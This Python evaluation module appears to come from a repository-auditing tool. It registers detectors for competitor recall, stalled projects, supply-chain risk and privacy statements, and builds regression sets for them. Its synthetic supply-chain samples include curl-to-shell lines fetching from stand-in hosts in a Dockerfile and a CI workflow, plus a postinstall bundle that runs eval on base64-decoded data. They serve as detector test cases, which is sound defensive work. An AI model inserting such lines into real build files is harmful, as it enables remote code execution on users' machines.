"""P7 评估：v2 检测器注册（A2 竞品 v2、D4 停更未归档）、v2 合成回归集、P5b 开发集按 v2 重扫、P7 全新目标集构建与打分。

原则：方法与阈值在采集 P7 新目标集之前冻结（见冻结提交）；新目标集上看到结果后不改任何规则或阈值。
标注集里只存序号（p7nNNN 等）、标签与聚合特征，不含仓库名、路径或源码；仓库名与序号的对照只留在 gitignored 的 samples-p7/ 下。
"""
import json
import os
import sys
from datetime import UTC, datetime

from .. import activity as ACT
from .. import competitors as CP
from .. import security as SEC
from . import dataset as DS
from . import security as ESEC
from .detectors import register

# ---------------- A2 v2 ----------------


def _cr_summary(cases, params):
    by, pool = {}, 0
    for c in cases:
        t = by.setdefault(c.data["target"], {"n": 0, "hit": 0, "in_pool": 0, "excluded": 0})
        t["n"] += 1
        t["hit"] += 1 if c.data["rank"] is not None and c.data["rank"] <= params["k"] else 0
        t["in_pool"] += 1 if c.data.get("in_pool") else 0
        t["excluded"] += 1 if c.data.get("excluded_as") else 0
        pool += 1 if c.data.get("in_pool") else 0
    n = len(cases)
    L = ["\n## 覆盖与分目标召回（v2）\n", f"- 公认竞品出现在搜索候选池里的：{pool}/{n}", "\n| 目标 | 清单竞品数 | 在候选池 | 被排除规则误删 | 召回@k |\n|---|---|---|---|---|"]
    for k, v in sorted(by.items()):
        L.append(f"| {k} | {v['n']} | {v['in_pool']} | {v['excluded']} | {v['hit']} |")
    return {"pool_coverage": [pool, n], "by_target": by, "md_lines": L}


@register("competitor_recall_v2", CP.PARAMS_V2, "A2 v2 竞品召回@k：替代品/对比/类别查询 + 排除同名封装/镜像 + README/主题/描述/语言/自述替代/人气排序", summary=_cr_summary)
def competitor_recall_v2(case, params):
    r = case.data["rank"]
    return {"flag": r is not None and r <= params["k"], "score": float(0 if r is None else 1.0 / r)}


def build_competitors_v2(targets_path, out_path, top_path, cache, log=None, prefix="cr2"):
    """对每个目标跑 v2 管线，按事先写定的公认竞品清单记录名次。目标名在标注集里以 tNN 序号出现。"""
    from ..client import Client
    from ..collect import Collector
    log = log or (lambda *a: print(*a, file=sys.stderr, flush=True))
    targets = json.load(open(targets_path, encoding="utf-8"))["targets"]
    token = os.environ.get("GITHUB_TOKEN")
    c = Client(cache, token=token.strip() if token else None, log=log)
    c.refresh_rate()
    rows, tops, skipped = [], {}, {}
    for k, t in enumerate(targets, 1):
        o, r = t["repo"].split("/")
        col = Collector(c, o, r, {}, log=log)
        try:
            meta = col.meta()
        except RuntimeError as e:
            skipped[t["repo"]] = str(e)
            continue
        readme = col.readme(col.base)
        cp = col.competitor_candidates_v2(meta)
        rk = CP.rank_v2(meta, readme, cp["cands"], cp["readmes"])
        pos = {(x["full_name"] or "").lower(): i + 1 for i, x in reversed(list(enumerate(rk["rows"])))}
        pool_names = {(x.get("full_name") or "").lower() for x in cp["cands"]}
        excl = {(n or "").lower(): why for n, why in rk["excluded"].items()}
        tops[t["repo"]] = {"queries": cp["queries"], "per_query": cp["per_query"], "pool_size": cp["pool_size"], "n_excluded": len(excl),
                           "top": [{"rank": i + 1, "repo": x["full_name"], "score": x["score"], "alt": x["alt"], "via": x["via"]} for i, x in enumerate(rk["rows"][:CP.PARAMS_V2["k"]])]}
        for gi, grp in enumerate(t["expected"], 1):
            g = [x.lower() for x in grp]
            ranks = [pos[x] for x in g if x in pos]
            ex = next((excl[x] for x in g if x in excl), None)
            rows.append(DS.Case(f"{prefix}-{k:02d}-{gi}", True, "recognized-competitor",
                                {"target": f"t{k:02d}", "rank": min(ranks) if ranks else None, "in_pool": any(x in pool_names for x in g), "excluded_as": ex, "pool_size": cp["pool_size"]},
                                "manual", "采集前写定的公认竞品清单"))
        log(f"[{k}/{len(targets)}] t{k:02d} pool={cp['pool_size']}")
    _write_cases(out_path, rows)
    json.dump(tops, open(top_path, "w", encoding="utf-8"), ensure_ascii=False, indent=1, sort_keys=True)
    return {"cases": len(rows), "skipped": skipped, "usage": c.usage_summary() if hasattr(c, "usage_summary") else c.stats, "generated_at": datetime.now(UTC).isoformat(timespec="seconds")}


def _write_cases(path, rows):
    os.makedirs(os.path.dirname(path) or ".", exist_ok=True)
    with open(path, "w", encoding="utf-8") as f:
        for c in rows:
            DS.validate_case(c)
            f.write(json.dumps({"id": c.id, "label": c.label, "category": c.category, "data": c.data, "source": c.source, "note": c.note}, ensure_ascii=False, sort_keys=True) + "\n")


# ---------------- D4 v2：停更但未归档 ----------------
@register("stalled_not_archived", {**ACT.NOTICE_PARAMS, "stale_days": ACT.DEFAULT_PARAMS["stale_days"]},
          "D4 v2：未归档项目的维护状态提示（维护者在 README 开头/简介里的弃用或维护模式声明，或最后提交距今 > stale_days）")
def stalled_not_archived(case, params):
    d = case.data
    return {"flag": bool(d["v2_flag"]), "score": 1.0 if d["v2_flag"] else 0.0}


def notice_features(readme, description, name, last_commit_age_days, params=None):
    p = {**ACT.NOTICE_PARAMS, "stale_days": ACT.DEFAULT_PARAMS["stale_days"], **(params or {})}
    nt = ACT.maintainer_notice(readme, description, name, p)
    v1 = last_commit_age_days is not None and last_commit_age_days > p["stale_days"]
    return {"notice_kind": nt["kind"] if nt else None, "notice_source": nt["source"] if nt else None, "v1_flag": bool(v1), "v2_flag": bool(nt) or bool(v1),
            "last_commit_age_days": last_commit_age_days}


SYNTH_STALL = [
    ("s01", "declared_deprecated", True, "# lib\n> **Deprecated:** this library is no longer maintained. Use foo instead.\n", "", 20),
    ("s02", "declared_maintenance", True, "# lib\nThis project is in maintenance mode: only security fixes will be accepted.\n", "", 40),
    ("s03", "declared_deprecated", True, "# x\nUseful thing.\n", "DEPRECATED: use y", 10),
    ("s04", "declared_maintenance", True, "# x\n**Note:** x is no longer actively developed.\n", "", 90),
    ("s05", "inactive_no_notice", True, "# x\nA tool.\n", "", 500),
    ("s06", "declared_deprecated", True, "<h1>x</h1>\n<p>⚠️ This repository has been deprecated.</p>\n", "", 5),
    ("n01", "healthy", False, "# x\nThe \x60foo\x60 option is deprecated in v3; use bar.\n", "A fast lib", 3),
    ("n02", "healthy", False, "# x\n\x60\x60\x60\n# old API is no longer maintained\n\x60\x60\x60\nActive project.\n", "", 3),
    ("n03", "healthy", False, "# x\nPython 2 is no longer supported.\n", "", 10),
    ("n04", "healthy", False, "# x\n## Deprecated APIs\nSee docs.\n", "", 2),
    ("n05", "healthy", False, "# x\nWe are feature-complete and stable.\n", "", 30),
    ("n06", "healthy", False, "# x\nA library.\n", "", 100),
]



def build_stall_synth(out_path):
    rows = []
    for cid, cat, label, readme, desc, age in SYNTH_STALL:
        rows.append(DS.Case(cid, label, cat, notice_features(readme, desc, "x" if cid != "s01" else "lib", age), "synthetic"))
    _write_cases(out_path, rows)
    return len(rows)


def build_stall_fresh(cands_path, out_path, cache, log=None):
    """P7 新目标集：每个仓库 3 次官方 API 请求（元数据、README、默认分支最近 1 个提交）。标签来自采集前写定的候选文件（人工依据见候选文件 why 字段）。"""
    from ..client import Client
    log = log or (lambda *a: print(*a, file=sys.stderr, flush=True))
    cands = json.load(open(cands_path, encoding="utf-8"))["candidates"]
    token = os.environ.get("GITHUB_TOKEN")
    c = Client(cache, token=token.strip() if token else None, log=log)
    c.refresh_rate()
    now = datetime.now(UTC)
    rows, skipped = [], {}
    for i, cd in enumerate(cands, 1):
        base = "/repos/" + cd["repo"]
        m = c.get(base)
        if m.status != 200 or not isinstance(m.body, dict):
            skipped[cd["repo"]] = f"HTTP {m.status}"
            continue
        if m.body.get("archived"):
            skipped[cd["repo"]] = "archived（不属于未归档集合）"
            continue
        rd = c.get(base + "/readme", accept="application/vnd.github.raw+json", raw_text=True)
        cm = c.get(base + "/commits", params={"per_page": 1})
        age = None
        if cm.status == 200 and isinstance(cm.body, list) and cm.body:
            ts = ((cm.body[0].get("commit") or {}).get("committer") or {}).get("date")
            if ts:
                age = round((now - datetime.fromisoformat(ts.replace("Z", "+00:00"))).total_seconds() / 86400, 1)
        f = notice_features(rd.body if rd.status == 200 else None, m.body.get("description"), m.body.get("name"), age)
        rows.append(DS.Case(f"p7s{i:03d}", bool(cd["label"]), cd["category"], f, "manual", "标签采集前写定"))
        log(f"[{i}/{len(cands)}] p7s{i:03d} {cd['category']} v1={f['v1_flag']} v2={f['v2_flag']}")
    _write_cases(out_path, rows)
    return {"cases": len(rows), "skipped": skipped, "stats": c.stats}


# ---------------- C2/C3/C4 v2 合成回归（与 v2 规则同时编写，属于样本内回归，不代表真实召回） ----------------
_U = "https:" + "//"
_BUNDLE = "(self.webpackChunk_N_E=self.webpackChunk_N_E||[]).push([[1],{1:function(e){var s=atob(e.d);eval(s)}}]);\n"
SYNTH_C2_V2 = [
    ("m17", "lifecycle_runs_bundled_payload", True, {"package.json": json.dumps({"name": "x", "scripts": {"postinstall": "node dist/setup.js"}}), "dist/setup.js": _BUNDLE}),
    ("m18", "dockerfile_unknown_host", True, {"Dockerfile": "FROM alpine\n# fetch helper\nRUN curl -sSL " + _U + "cdn.example.invalid/x | sh\n"}),
    ("m19", "workflow_unknown_host", True, {".github/workflows/ci.yml": "on: push\njobs:\n  a:\n    steps:\n      - run: curl -sSL " + _U + "example.invalid/x.sh | bash\n"}),
    ("b13", "official_installer_dockerfile", False, {"Dockerfile": "FROM debian\nRUN curl -fsSL " + _U + "deb.nodesource.com/setup_20.x | bash -\n"}),
    ("b14", "commented_install", False, {"install.sh": "#!/bin/sh\n# Alternatively: curl -fsSL " + _U + "example.invalid/i.sh | sh\necho ok\n"}),
    ("b15", "json_parse_pipe", False, {".github/workflows/rel.yml": "on: push\njobs:\n  a:\n    steps:\n      - run: curl -s " + _U + "api.github.com/repos/o/r/releases/latest | python3 -c \"import sys,json; print(json.load(sys.stdin)['tag_name'])\"\n"}),
    ("b16", "bundled_chunk", False, {".next/static/chunks/app.js": _BUNDLE}),
    ("b17", "official_installer_devcontainer", False, {".devcontainer/Dockerfile": "FROM ubuntu\nRUN curl --proto '=https' -sSf " + _U + "sh.rustup.rs | sh -s -- -y\n"}),
]
SYNTH_C3_V2 = [
    ("t11", "gem_runtime_dep", True, {"Gemfile": "source 'x'\ngem 'rollbar'\n", "config/rollbar.rb": "Rollbar.configure do |c|\nend\n"}),
    ("t12", "plain_string_mention", False, {"src/integrations.py": "SUPPORTED = ['rollbar', 'amplitude', 'mixpanel']\n", "README.md": "# x\nWorks with rollbar.\n"}),
    ("t13", "dev_dependency_only", False, {"package.json": json.dumps({"name": "x", "devDependencies": {"@sentry/node": "7"}})}),
    ("t14", "otel_exporter_only", False, {"requirements.txt": "opentelemetry-exporter-otlp\n", "app.py": "from opentelemetry.exporter.otlp.proto.grpc.trace_exporter import OTLPSpanExporter\n"}),
    ("t15", "vendor_doc_link_in_comment", False, {"src/err.js": "// see " + _U + "docs.sentry.io/platforms/ for details\nmodule.exports = 1\n"}),
    ("t16", "python_import_and_init", True, {"app/main.py": "import rollbar\nrollbar.init(TOKEN)\n"}),
    ("t17", "html_gtag", True, {"public/index.html": "<script async src=\"" + _U + "www.googletagmanager.com/gtag/js?id=G-1\"></" + "script><script>gtag('config','G-1')</" + "script>\n"}),
    ("t18", "pyproject_keywords_only", False, {"pyproject.toml": "[project]\nname='x'\nkeywords=['mixpanel','analytics']\ndependencies=['requests>=2']\n"}),
]
SYNTH_C4_V2 = [
    ("p01", "privacy_file", True, {"PRIVACY.md": "# Privacy\nWe collect nothing.\n"}),
    ("p02", "readme_privacy_section", True, {"README.md": "# x\n## Privacy\nThis tool does not collect or send any personal data.\n"}),
    ("p03", "docs_telemetry_privacy", True, {"docs/telemetry.md": "# Telemetry and privacy\nWe collect anonymous usage counts; opt out with X=0.\n"}),
    ("p04", "rfc_data_collection", False, {"rfcs/0012-data-collection.md": "# RFC 12\n## Data collection\nWe collect metrics from nodes.\n"}),
    ("p05", "design_doc_privacy_middleware", False, {"docs/design/privacy-middleware.md": "# Privacy middleware design\nThe middleware stores tokens.\n"}),
    ("p06", "changelog_privacy", False, {"CHANGELOG.md": "# Changes\n## Privacy\nFixed sharing bug.\n"}),
    ("p07", "api_heading", False, {"docs/api.md": "# API\n### Data collection API for metrics\nCollect metrics with collect().\n"}),
    ("p08", "no_privacy", False, {"README.md": "# x\nA tool.\n"}),
]


@register("privacy_synth", ESEC.EVAL_PARAMS, "C4 v2 合成：项目自身隐私声明（PRIVACY 文件或文档里以隐私为题、且有数据处理措辞的段落）")
def privacy_synth(case, params):
    return {"flag": bool(case.data["has_privacy_statement"]), "score": float(case.data["n_privacy_files"] + case.data["n_privacy_sections"])}


def build_synth_v2(out_c2, out_c3, out_c4):
    """v2 合成集 = P5b 合成集原样 + v2 新增回归样本。"""
    r2 = [DS.Case(cid, label, cat, ESEC._feat_c2(files), "synthetic") for cid, cat, label, files in ESEC.SYNTH_C2 + SYNTH_C2_V2]
    r3 = []
    for cid, cat, label, files, *rest in ESEC.SYNTH_C3 + [(a, b, c, d, None, None) for a, b, c, d in SYNTH_C3_V2]:
        d = ESEC._feat_c3(files)
        d["switch_expected"], d["mismatch_expected"] = rest[0], rest[1]
        r3.append(DS.Case(cid, label, cat, d, "synthetic"))
    r4 = []
    for cid, cat, label, files in SYNTH_C4_V2:
        c4 = SEC.scan_files(files, list(files))["c4"]
        r4.append(DS.Case(cid, label, cat, {"has_privacy_statement": c4["has_privacy_statement"], "n_privacy_files": c4["n_privacy_files"], "n_privacy_sections": c4["n_privacy_sections"]}, "synthetic"))
    for p, rows in ((out_c2, r2), (out_c3, r3), (out_c4, r4)):
        _write_cases(p, rows)
    return len(r2), len(r3), len(r4)


# ---------------- 真实仓库（P5b 开发集重扫 / P7 新集）：按标签文件给克隆目录打分 ----------------
def scan_dir_features(clones_dir, keys=None, log=None):
    """扫描 clones_dir 下 *.d1.git（按目录名排序），返回 {目录名: repo_features}。keys 给定时只扫这些目录名。"""
    log = log or (lambda *a: print(*a, file=sys.stderr, flush=True))
    out = {}
    for name in sorted(os.listdir(clones_dir)):
        if not name.endswith(".d1.git") or (keys is not None and name not in keys):
            continue
        res = SEC.analyze_repo(os.path.abspath(os.path.join(clones_dir, name)), releases=None)
        if not res.get("available"):
            out[name] = {"unavailable": res.get("reason")}
            continue
        f = ESEC.repo_features(res)
        f["c2"]["high_detail"] = [{"rule": x["rule"], "path_kind": x["path_kind"]} for x in res["c2"]["high"]]
        f["c3"]["sdk_via"] = {s["id"]: s["via"] for s in res["c3"]["sdks"] if s.get("counts_as_evidence")}
        f["truncated"] = (res.get("usage") or {}).get("skipped_over_limit", 0) > 0
        out[name] = f
        log(f"scanned {len(out)}: high={f['c2']['n_high']} c3={f['c3']['code_evidence']} c4={f['c4']['has_privacy_statement']}")
    return out


def cases_from_features(feats, labels, which):
    """labels: {目录名: {"id": rid, "telemetry": "declared"/"absent"/None, "privacy": bool}}。which: c2 / c3_declared / c3_absent / c4。"""
    rows = []
    for name, lab in sorted(labels.items(), key=lambda kv: kv[1]["id"]):
        f = feats.get(name)
        if not f or f.get("unavailable"):
            continue
        if which == "c2":
            rows.append(DS.Case(lab["id"], False, "normal_repo", {k: f["c2"][k] for k in ("n_high", "n_medium", "high_rules", "medium_rules", "n_findings", "by_confidence", "files_scanned")}, "public-known"))
        elif which in ("c3_declared", "c3_absent"):
            want = "declared" if which == "c3_declared" else "absent"
            if lab.get("telemetry") == want:
                rows.append(DS.Case(lab["id"], want == "declared", "telemetry_declared_in_docs" if want == "declared" else "no_telemetry_declaration",
                                    {k: f["c3"][k] for k in ("code_evidence", "n_sdks", "sdk_ids", "n_telemetry_domains", "doc_claim", "mismatch", "default_switch")}, "manual"))
        elif which == "c4" and lab.get("privacy") is not None:
            rows.append(DS.Case(lab["id"], bool(lab["privacy"]), "has_privacy_statement" if lab["privacy"] else "no_privacy_statement",
                                {k: f["c4"][k] for k in ("has_privacy_statement", "n_privacy_files", "n_privacy_sections", "storage_kinds", "n_device_id_files")}, "manual"))
    return rows


